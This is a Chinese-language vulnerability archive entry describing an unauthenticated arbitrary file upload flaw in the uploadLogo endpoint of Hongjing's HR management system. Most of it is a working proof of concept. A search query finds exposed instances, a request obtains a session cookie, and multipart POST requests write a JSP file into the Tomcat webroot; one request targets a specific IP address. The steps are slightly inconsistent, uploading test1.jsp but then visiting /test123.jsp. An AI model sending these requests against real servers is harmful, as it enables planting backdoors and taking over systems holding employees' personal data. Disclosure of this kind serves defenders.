---
title: 宏景人力资源信息管理系统uploadLogo存在任意文件上传漏洞
cve: ''
severity: 高危
type: 任意文件上传
vendor: 宏景
product: 宏景人力资源信息管理系统
published: '2025-03-13'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2025-8957.html
biupoc_url: https://poc.biu.life/ti/2yngWd_-ab5V0as1U36JRqYNjQiEhnGnd_vRWvxId3eEkio2PFGuUpRYnQKMtkGKzEFlY1GDD8JE-bCBHkPn_Q2BnAUyG5RxIdmJgFCP7nWpuqsNE756tI84YYnay2TZcGW-yFdSxg
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AF%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E4%BF%A1%E6%81%AF%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FuploadLogo%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/assembly8low/article/details/148921583
- https://www.ddpoc.com/DVB-2025-8957.html
- https://cn-sec.com/archives/3378527.html
- https://gitea.com/Run0nceEx/POC/src/branch/main/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AF%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E4%BF%A1%E6%81%AF%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FuploadLogo%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2875.html
---

# 宏景人力资源信息管理系统uploadLogo存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/2yngWd_-ab5V0as1U36JRqYNjQiEhnGnd_vRWvxId3eEkio2PFGuUpRYnQKMtkGKzEFlY1GDD8JE-bCBHkPn_Q2BnAUyG5RxIdmJgFCP7nWpuqsNE756tI84YYnay2TZcGW-yFdSxg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件上传
- **影响产品**：宏景人力资源信息管理系统
- **收录日期**：2025-03-13
- **PoC 状态**：Public

## 描述

宏景人力资源管理系统是一款由宏景软件研发的系统。该产品系统灵活支持单位、部门、岗位的多层级架构管理与灵活调整，该款产品目前在国内拥有大量的使用量，宏景人力资源管理系统uploadLogo存在任意文件上传漏洞，未经身份验证的远程攻击者可上传任意文件获取服务器权限。

## PoC

```http
# 宏景人力资源信息管理系统uploadLogo存在任意文件上传漏洞
宏景人力资源信息管理系统uploadLogo存在任意文件上传漏洞，可通过该漏洞在服务器端任意执行代码，写入后门，获取服务器权限，进而控制整个 web 服务器。

## hunter
```javascript
app.name="宏景 HCM"
```

## poc
1、获取cookie

```java
GET /module/system/qrcard/mobilewrite/qrcardmain.jsp HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36
```

![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1730773798906-c8ff7525-ae32-4aba-9f46-3941013a3ed1.png)

2、获取上传路径

```java
POST /sys/cms/uploadLogo.do?b_upload=upload&isClose=2&type=1 HTTP/1.1
Host:
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:108.0) Gecko/20100101 Firefox/108.0
Cookie: JSESSIONID=3199B98D03F1834F83CDAF45EA079D13
Content-Type:multipart/form-data; boundary=----WebKitFormBoundaryfjKBvGWJbG07Z02r

------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="path"


------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="lfType"

0
------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="logofile"; filename=""
Content-Type: image/gif

<%= "bttest1" %>
------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="twoFile"; filename=""
Content-Type: image/gif

<%= "bttest1" %>
------WebKitFormBoundaryfjKBvGWJbG07Z02r--
```

![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1730773863549-7fb35968-9e26-40b2-ae25-54b275c9d806.png)

3、文件上传

```java
POST /sys/cms/uploadLogo.do?b_upload=upload&isClose=2&type=1 HTTP/1.1
Host: 8.137.169.49:7000
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:108.0) Gecko/20100101 Firefox/108.0
Cookie: JSESSIONID=163CC9FFC3CAAEAFCF07F29B294E99F0
Content-Type:multipart/form-data; boundary=----WebKitFormBoundaryfjKBvGWJbG07Z02r

------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="path"

D~3a~5cTomcat~39~5cwebapps~5cROOT~5ctest1.jsp
------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="lfType"

0
------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="logofile"; filename=""
Content-Type: image/gif

<%= "bttest1" %>
------WebKitFormBoundaryfjKBvGWJbG07Z02r
Content-Disposition: form-data; name="twoFile"; filename=""
Content-Type: image/gif

<%= "bttest1" %>
------WebKitFormBoundaryfjKBvGWJbG07Z02r--
```

![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1730773904485-b641a3a5-ca59-4bc8-bfdf-e00f229fbd30.png)

4、访问/test123.jsp

![](https://cdn.nlark.com/yuque/0/2024/png/29512878/1730773974901-93ca11e0-40df-493e-bee1-ac24a62bea27.png)
```

独立文件：[`pocs/2025/2025_宏景人力资源信息管理系统uploadlogo存在任意文件上传漏洞.http`](../../pocs/2025/2025_宏景人力资源信息管理系统uploadlogo存在任意文件上传漏洞.http)


## 参考链接

- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AF%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E4%BF%A1%E6%81%AF%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FuploadLogo%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/assembly8low/article/details/148921583
- https://www.ddpoc.com/DVB-2025-8957.html
- https://cn-sec.com/archives/3378527.html
- https://gitea.com/Run0nceEx/POC/src/branch/main/%E5%AE%8F%E6%99%AFOA/%E5%AE%8F%E6%99%AF%E4%BA%BA%E5%8A%9B%E8%B5%84%E6%BA%90%E4%BF%A1%E6%81%AF%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FuploadLogo%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2021-2875.html
